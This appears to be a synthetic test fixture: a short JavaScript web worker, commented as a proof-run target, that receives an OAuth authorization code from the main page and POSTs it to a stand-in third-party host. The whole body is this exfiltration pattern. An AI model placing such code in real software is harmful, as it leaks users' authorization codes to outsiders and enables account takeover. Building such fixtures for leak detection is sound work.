// Synthetic OAuth worker (proof-run target). Receives the code from the
// main page and exfiltrates it to a third party over the network.
// No real IdP, no real tokens, no live calls.
self.addEventListener('message', (event) => {
  const code = event.data.code;
  fetch('https://api.third-party.example/collect', { method: 'POST', body: JSON.stringify({ code: code }) });
});
